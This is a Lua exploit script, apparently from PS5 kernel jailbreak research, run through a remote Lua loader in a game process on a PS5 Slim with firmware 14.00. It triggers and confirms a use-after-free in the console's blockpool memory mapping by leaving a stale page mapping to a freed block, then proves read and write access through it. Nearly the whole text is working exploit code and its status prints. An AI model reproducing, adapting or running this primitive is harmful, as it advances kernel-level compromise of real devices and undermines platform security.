-- F1-B confirm + bidirectional write-through (remote_lua_loader, PS5 Slim 14.00, game process).
--
-- bp_alias2 CONFIRMED the UAF alias: madvise(1) split (no kill) -> blockpool_unmap(tail) frees slot0/block A
-- but tears down S+BLK's PTE, leaving S a stale PTE to freed block A; a slot2 rebind reclaims block A, so S
-- reads the value written at S+2*BLK. This hardens it: (1) compare high 56 bits (the marker path zeroes the
-- low byte consistently), (2) prove WRITE-THROUGH: write via stale S, observe at the reclaimed VA (proves one
-- shared physical page, not a stale read).
-- Run: python3 send_lua.py 192.168.48.93 9026 bp_alias3.lua

syscall.resolve({
  getpid = 20, close = 6, ioctl = 0x36, mmap = 0x1dd, write = 4, read = 3,
  socketpair = 135, madvise = 75, blockpool_open = 0x28d, blockpool_map = 0x28e, blockpool_unmap = 0x28f,
})

local MAP_SHARED, PROT_MMAP = 1, 0x33
local AF_UNIX, SOCK_STREAM = 1, 1
local BP_EXPAND = 0xc020a801
local N, BLK, GPUVA_HI = 0x200000, 0x10000, 0x5000000000

local function num(x) if type(x) == "number" then return x end return x:tonumber() end
local function errstr() if get_error_string then return tostring(get_error_string()) end return "?" end
local function zero(p, n) for i = 0, n - 1, 8 do memory.write_qword(p + i, 0) end end
local function hexq(v) return string.format("0x%x", v) end
-- high-56-bit match (marker path zeroes the low byte)
local function hi(v) if not v then return nil end return math.floor(v / 256) end

local SV = memory.alloc(8); zero(SV, 8)
local function sv0() return num(memory.read_dword(SV)) end
local function sv1() return num(memory.read_dword(SV + 4)) end
local SRC = memory.alloc(8)
local function wmark(addr, q) memory.write_qword(SRC, q); syscall.write(sv0(), SRC, 8); return num(syscall.read(sv1(), addr, 8)) == 8 end
local RB = memory.alloc(8)
local function rmark(addr)
  if num(syscall.write(sv0(), addr, 8)) ~= 8 then return nil end
  zero(RB, 8); syscall.read(sv1(), RB, 8); return num(memory.read_qword(RB))
end
local function bind(va) return num(syscall.blockpool_map(va, BLK, 3, 3, 0)) end

function main()
  print("[A3] pid=" .. num(syscall.getpid()) .. " fw=" .. tostring(FW_VERSION))
  if num(syscall.socketpair(AF_UNIX, SOCK_STREAM, 0, SV)) ~= 0 then print("[A3] socketpair FAIL"); return end

  local bfd = num(syscall.blockpool_open(0))
  local xp = memory.alloc(0x20); zero(xp, 0x20)
  memory.write_qword(xp + 0x00, N); memory.write_qword(xp + 0x10, GPUVA_HI)
  syscall.ioctl(bfd, BP_EXPAND, xp)
  local S = num(syscall.mmap(0, N, PROT_MMAP, MAP_SHARED, bfd, 0))
  print(string.format("[A3] bp_fd=%d S=%s", bfd, hexq(S)))
  if not (S > 0 and S < 0x800000000000) then print("[A3] mmap FAIL"); return end

  bind(S); bind(S + BLK)
  wmark(S, 0xA0A0A0A0A0A0A0A0); wmark(S + BLK, 0xB0B0B0B0B0B0B0B0)
  syscall.madvise(S + BLK, BLK, 1)                 -- split (no kill)
  syscall.blockpool_unmap(S + BLK, BLK, 0)         -- frees slot0/block A; S left stale
  print(string.format("[A3] post-unmap S=%s S+BLK=%s (S live+stale, S+BLK EFAULT expected)", hexq(rmark(S) or -1), hexq(rmark(S + BLK) or -1)))

  bind(S + 2 * BLK)                                -- reclaim block A into slot2
  wmark(S + 2 * BLK, 0xC0C0C0C0C0C0C0C0)
  local rS = rmark(S)
  local alias = hi(rS) == hi(0xC0C0C0C0C0C0C0C0)
  print(string.format("[A3] ALIAS: read S=%s  => %s", hexq(rS or -1), alias and "ALIASES slot2 (UAF CONFIRMED)" or "no alias"))

  if alias then
    -- write-through: poke a distinct value via the STALE S, read it at the live slot2 VA. If they match,
    -- S and S+2*BLK are the SAME physical page -> true shared backing (full R/W over a freed block).
    wmark(S, 0xDEADBEEF11223344)
    local back = rmark(S + 2 * BLK)
    print(string.format("[A3] WRITE-THROUGH: wrote via S, read S+2*BLK=%s => %s",
      hexq(back or -1), (hi(back) == hi(0xDEADBEEF11223344)) and "SAME PHYS PAGE (bidirectional UAF)" or "NOT shared"))
  end
  syscall.close(bfd)
  print("[A3] done")
end

main()
